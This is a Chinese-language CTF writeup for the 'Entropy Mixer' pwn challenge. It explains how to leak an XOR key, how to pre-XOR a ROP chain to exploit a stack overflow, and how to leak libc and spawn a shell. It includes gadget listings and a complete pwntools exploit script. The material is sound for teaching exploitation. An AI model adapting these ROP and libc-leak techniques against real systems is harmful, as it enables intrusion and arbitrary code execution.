# Entropy Mixer — Writeup / 解题指南

> 比赛：BlitzCTF 2025 ｜ 类别：pwn ｜ 题目作者：Kaiz0r ｜ 解题参考：T4K1 @al-wasmo
> 靶机：`nc target 9999`（socat + pty,raw,echo=0；Ubuntu 24.04 / glibc 2.39）
> 附件：`chall`（ELF64, 动态链接, not stripped, 源文件名 `chall.c`）

> **一句话思路**：菜单选项 1 用“全 0 输入”直接泄漏随机 XOR 密钥；选项 2 存在 `read(0, buf, 0x1000)` 栈溢出，但输入会被密钥再 XOR 一次，因此先把 ROP payload 与密钥 XOR，让它在 `xor_encrypt` 之后还原成真正的 ROP 链。由于二进制里没有 `pop rdi/rsi/rdx` 也没有 `__libc_csu_init`，需要分阶段：先泄漏栈地址，再借助 `entropy_diagnostic` 里的 `write` 调用片段（`0x401507`）做任意地址读来泄漏 libc，最后用 libc gadget 起 shell 读 `flag.txt`。

---

## 1. 题目信息与侦察

描述：*Entropy is the backbone of randomness, but is it always reliable?*

### 1.1 checksec（本仓库二进制，base = `0x400000`）

| 保护 | 状态 |
| --- | --- |
| RELRO | **Full RELRO**（GOT 在加载时已解析并设只读，无法改 GOT） |
| Stack Canary | **无** |
| NX | **启用**（栈不可执行，不能塞 shellcode） |
| PIE | **关闭**（`0x400000`，地址固定） |

> 说明：题目原版二进制可能带 `RUNPATH=libc/` 与不同加载基址，但保护相同；本仓库 rebuild 版本用系统 libc（Ubuntu 24.04），地址以本文件实际反汇编为准。**用 pwntools `ELF('chall')` 取符号即可自动适配，不要硬编码。**

### 1.2 关键函数（`objdump -d chall`）

| 函数 | 地址 | 作用 |
| --- | --- | --- |
| `generate` | `0x401319` | 填充全局 `entropy` 缓冲（**作为构造函数运行，见下**） |
| `get_rdtsc` | `0x4012f6` | `clock_gettime(1,…)`，返回 `tv_nsec` |
| `init` | `0x4013e0` | `setbuf(stdin/stderr/stdout,0)` |
| `xor_encrypt` | `0x401427` | `buf[i] ^= entropy[i % 32]` |
| `entropy_diagnostic` | `0x401496` | 菜单 1：读输入→XOR→回显 |
| `entropy_injection` | `0x40152e` | 菜单 2：读输入→XOR→**栈溢出** |
| `show_menu` | `0x401589` | 打印菜单 |
| `main` | `0x401611` | `init()` + 循环菜单 |

### 1.3 关键点：`generate()` 是构造函数（`.init_array`）

`main` 里并没有显式调用 `generate`，但 `.init_array` 有两个条目：

```
.init_array:  0x004012f0 (frame_dummy)   0x00401319 (generate)
```

也就是说 `generate` 在 `main` 之前作为构造函数运行，把全局 `entropy`（`.bss @ 0x404060`，44 字节）填成：

| 偏移 | 内容 | 来源 |
| --- | --- | --- |
| `0..16` | 16 字节真随机 | `read(open("/dev/urandom",0), entropy, 16)` |
| `16..32` | 16 字节 | `gettimeofday()` 的 `tv_sec`+`tv_usec` |
| `32..36` | 4 字节 | `getpid()` |
| `36..44` | 8 字节 | `get_rdtsc()`（`tv_nsec`） |

而 `xor_encrypt` 只用 `entropy[i % 32]`，所以 **XOR 密钥 = `entropy[0:32]` = 16 字节 urandom + 16 字节时间**。由于前 16 字节来自 `/dev/urandom`，密钥**不可预测，必须运行时泄漏**——这正是“entropy isn’t always reliable”的双关：它看似随机，但你能在选项 1 里把它整套偷出来。

---

## 2. 漏洞分析

### 2.1 `entropy_diagnostic`（菜单 1）—— 密钥泄漏原语

```c
// 伪代码（buf 在 rbp-0x50，帧 0x50）
puts("[+] Provide diagnostic input: ");
n = read(0, buf, 0x40);     // 读最多 64 字节，buf 80 字节，这里不溢出
xor_encrypt(buf, n);        // buf[i] ^= entropy[i%32]
puts("[+] Diagnostic result: ");
write(1, buf, n);           // 把 XOR 后的内容打回来
```

**泄漏手法**：发送 64 个 `0x00`。因为 `0 ^ key = key`，回显的 64 字节就是密钥（`key[0..31]` 重复两次）。取前 32 字节即得完整 XOR 密钥。

### 2.2 `entropy_injection`（菜单 2）—— 栈溢出 + XOR 扭曲

```c
// buf 在 rbp-0x50（80 字节）
puts("[+] Injecting entropy into system: ");
n = read(0, buf, 0x1000);   // ★ 读 0x1000 字节进 80 字节 buf —— 栈溢出
xor_encrypt(buf, n);        // ★ 整段输入(含 ROP 链)被密钥再 XOR 一次
puts("[+] Processing injected entropy...");
return;                      // leave; ret —— 劫持点
```

- 栈布局：`buf`(`rbp-0x50`) → `saved rbp`(`rbp`) → `ret addr`(`rbp+0x8`)
- **到返回地址的偏移 = `0x50 + 8 = 0x58 = 88` 字节**。
- 无 canary，直接覆盖返回地址即可做 ROP。
- **扭曲点**：`xor_encrypt(buf, n)` 在 `ret` 之前把**整段输入**（含 88 字节填充后的 ROP 链）按 `entropy[i%32]` 再 XOR 一次。所以**最终落到栈上的值 = 你发送的字节 ^ 密钥**。

**核心对策（全题关键）**：设期望落栈的 ROP payload 为 `D`。发送 `S`，令 `S[i] = D[i] ^ key[i % 32]`。程序 XOR 后栈上还原成 `D`。**每个发往选项 2 的 payload 都必须先和泄漏出来的 32 字节密钥做周期 XOR。**（漏掉这一步是本题最常见失败原因——ROP 地址被密钥搅乱，ret 时崩溃。）

### 2.3 gadget 清单（已对本二进制核实）

可用：

```
0x40101a  ret                         （栈对齐用）
0x4012dd  pop rbp ; ret
0x401317  leave ; ret                 （栈迁移用）
0x401014  call rax
0x40126c  jmp rax
0x401313  mov rax, [rbp-0x8] ; leave ; ret
0x401507  mov rdx,[rbp-8]; lea rax,[rbp-0x50]; mov rsi,rax; mov edi,1; call write   ← write(1, [rbp-0x50], [[rbp-0x8]])
0x4014ca  lea rax,[rbp-0x50]; mov edx,0x40; mov rsi,rax; mov edi,0; call read        ← read(0, [rbp-0x50], 0x40)（任意写原语）
```

不可用：**无 `pop rdi/rsi/rdx`，无 `__libc_csu_init`，无 `syscall`**（glibc 2.34 起已移除 csu）。因此无法直接在二进制内控制函数参数，必须借助上面两个“调用片段 + `pop rbp` 栈迁移”来构造任意读写。

符号（pwntools 会自动取）：

```
main 0x401611   printf@plt 0x401170   puts@plt 0x401120
write@plt 0x401140   read@plt 0x4011a0   open@plt 0x4011d0   entropy 0x404060
GOT(Full RELRO 已解析，含真实 libc 地址):
  puts 0x403f78  write 0x403f88  printf 0x403fa0  read 0x403fb8  open 0x403fd0
```

---

## 3. 利用流程（分阶段）

> 每次发往菜单选项 2 的 payload 都要 `xor(payload, leaked_key)`（32 字节周期）。下面 `send2()` 即表示“选 2 → 发已 XOR 的 payload”。

### 阶段 0：泄漏 32 字节密钥

1. `sendlineafter(">", "1")`（菜单项）。
2. `send(b"\x00" * 64)`（诊断输入）。
3. 收到 `"Diagnostic result:\n"` 后读 64 字节 → `key = recv(32)`（或 `recv(64)` 取前 32）。

### 阶段 1：泄漏一个栈地址（为阶段 2 选 `rbp` 做准备）

`entropy_injection` 末尾 `puts("[+] Processing injected entropy...")` 之后，`rdi` 残留一个指向 stdout/FILE 内部或栈区的指针（glibc 行为）。链：

```
ret  →  printf@plt  →  puts@plt  →  main
```

- `printf(rdi)` 从残留指针处打印（多为空串/少量字节）。
- 随后 `puts(rdi)` 把残留指针指向的栈数据按字节打印到 `\n`，得到一个**栈地址**。
- `ret → main` 让菜单循环，准备下一轮。

解析时要按目标 glibc 2.39 的实际回显调对齐（多收/少收一个换行）。记为 `stack_leak`。

### 阶段 2：借 `0x401507` 的 write 片段泄漏 libc

`0x401507` 片段等价 `write(1, [rbp-0x50], [[rbp-0x8]])`。用 `pop rbp; ret`（`0x4012dd`）把 `rbp` 指到一段栈上，使得 `[rbp-0x8]` 处是一个小正整数（=写入字节数，例如 8），且 `[rbp-0x50]` 指向一个 libc 指针（栈上 `__environ`、`saved libc ptr` 等）。

链（payload 落栈后）：

```
ret  →  printf@plt  →  pop rbp(0x4012dd)  →  (stack_leak + OFF)
     →  0x401507(write片段)  →  ret  →  ret  →  main
```

- `OFF` 是经验偏移：在目标栈布局里选一个满足上述条件的 `rbp`。可先在本地 gdb/docker 里 `cyclic` + 观察栈，或直接对收到的若干 8 字节做枚举：循环尝试不同 `OFF`，把 `write` 回显解析成 6/7 字节指针，命中形如 `0x7f...` 的即为 libc 指针。
- 得到 `leak`（某 libc 符号的真实地址）。

**算 libc 基址**：`libc.address = leak - sym_offset`。`sym_offset` 必须对应目标 libc（Ubuntu 24.04 的 `libc.so.6`）。**推荐做法：不要硬编码 offset，用泄漏到的地址配合本地同名 libc 或 libc-database 匹配**；最稳的是直接把目标环境 `/lib/x86_64-linux-gnu/libc.so.6` 拉下来加载到 pwntools `ELF`，再按符号差计算。也可同时泄漏多个 GOT 项（`puts/write/read`）交叉验证匹配。

### 阶段 3：起 shell

libc 一旦定位，用 libc 内的 gadget（libc 里有大量 `pop rdi`、`/bin/sh`、`system`、`execve`）：

最稳的最终链（落栈 payload，记得 `xor(…,key)`）：

```
pop_rdi(libc) → binsh(libc) → ret(0x40101a, 对齐) → system(libc)
```

其中：
- `pop_rdi` = `libc.address + (libc 内 pop rdi; ret 的偏移)`，用 `ROP(libc).find_gadget(['pop rdi','ret'])` 或 `next(libc.search(b'\x5f\xc3')) + libc.address` 类方式取。
- `binsh` = `next(libc.search(b"/bin/sh\x00"))`。
- `system` = `libc.sym.system`。

`socat pty` 下 `system("/bin/sh")` 即得交互 shell。随后：

```
cat flag.txt        # 文件在容器 CWD：/challenge/flag.txt
```

> 备选终局（无需 `system`）：用 libc 的 `pop rax; pop rdi; pop rsi; pop rdx; syscall` 组合直接 `execve("/bin/sh", 0, 0)`。原题 writeup 用了一个 libc 内的 `mov rdi,rsp;…;syscall` 一次性 gadget；本 rebuild 版 libc 偏移不同，需在目标 libc 里重新搜等价 gadget。

---

## 4. 参考解题脚本（pwntools，已加 XOR 预补偿与动态 libc 注释）

```python
from pwn import *

context.binary = elf = ELF("./chall")          # 用本文件取符号，自动适配地址
context.log_level = "info"

# 目标 libc（Ubuntu 24.04）。理想情况下从目标环境拷出同名文件加载；
# 没有则用泄漏地址配合 libc-database 匹配后再赋值。
libc = ELF("./libc.so.6")                     # 占位：替换为目标 libc

def send2(p, key, data):
    """菜单选项 2：发送 xor(data, key) 让 xor_encrypt 后还原成 data。"""
    p.sendlineafter(b">", b"2")
    p.send(bytes(b ^ key[i % 32] for i, b in enumerate(data)))

p = remote("target", 9999)

# ---- 阶段 0：泄漏 32 字节密钥 ----
p.sendlineafter(b">", b"1")
p.send(b"\x00" * 64)
p.recvuntil(b"Diagnostic result:\n")
p.recvline()                       # 空行/提示
key = p.recv(64)[:32]
log.info("entropy key = %s" % key.hex())

# ---- 阶段 1：泄漏栈地址 ----
ret      = 0x40101a
pop_rbp  = 0x4012dd
chain1 = b"A" * 88 + flat([ret, elf.plt.printf, elf.plt.puts, elf.sym.main])
send2(p, key, chain1)
p.recvuntil(b"...")
p.recvline()
stack_leak = u64(p.recvline().strip().ljust(8, b"\x00"))
log.info("stack_leak = %#x" % stack_leak)

# ---- 阶段 2：借 0x401507 的 write 片段泄漏 libc ----
# OFF 需按目标 glibc 2.39 栈布局调；用循环枚举命中 0x7f.. 指针最稳。
write_call_site = 0x401507
OFF = 0x1c0                      # 经验偏移，目标不同需校准
chain2 = b"A" * 88 + flat([
    ret, elf.plt.printf, pop_rbp, stack_leak + OFF,
    write_call_site, ret, ret, elf.sym.main,
])
send2(p, key, chain2)
p.recvuntil(b"...")
p.recvline()
# write 片段回显若干字节；解析出 6/7 字节 libc 指针
raw = p.recv(timeout=1)
leak = u64(raw.split(b"\n")[0].ljust(8, b"\x00"))
log.info("libc leak = %#x" % leak)

# 用目标 libc 的对应符号偏移计算基址（这里以 puts 为例，请按实际命中符号替换）
libc.address = leak - libc.sym.puts
log.info("libc base = %#x" % libc.address)

# ---- 阶段 3：system("/bin/sh") ----
pop_rdi = next(libc.search(b"\x5f\xc3")) + libc.address          # pop rdi ; ret
binsh   = next(libc.search(b"/bin/sh\x00"))
system  = libc.sym.system
chain3 = b"A" * 88 + flat([pop_rdi, binsh, ret, system])
send2(p, key, chain3)

p.sendline(b"cat flag.txt")
p.interactive()
```

> 脚本里 `OFF`、阶段 1/2 的 `recvline()` 对齐、`libc.sym.puts` 的符号名都需要**对着运行中的目标微调**：先本地（同 Ubuntu 24.04 docker）跑通，再打远程。本仓库 rebuild 版与原题 writeup 的 libc/基址不同，**不要照抄原题的硬编码偏移**（如 `0x2a28b0`、`0x583ec`），一律用上面“泄漏→匹配 libc→动态算 offset”的方式。

---

## 5. 取 flag

拿到 shell 后：

```
$ cat flag.txt
***REDACTED***
```

flag 位于容器工作目录 `/challenge/flag.txt`（即二进制所在目录）。把找到的 flag 提交即可。

---

## 6. 失败排查清单（针对本题）

- 选项 2 的 payload **没做 `xor(…, key)` 预补偿** → `ret` 时地址被密钥搅乱直接崩。**务必每个发往选项 2 的 payload 都 XOR。**
- 偏移用错（写成 64/80 而非 **88**）→ 链错位。
- 阶段 1/2 回显对齐错误 → 泄漏值解析出错；用 `recv` + 调试打印逐字节看。
- libc 偏移照抄原题（不同 libc）→ `system`/`pop rdi` 地址错。务必按目标 libc 重新算。
- pty 下 `read` 可能分次返回；payload 用一次 `p.send()` 整体发出。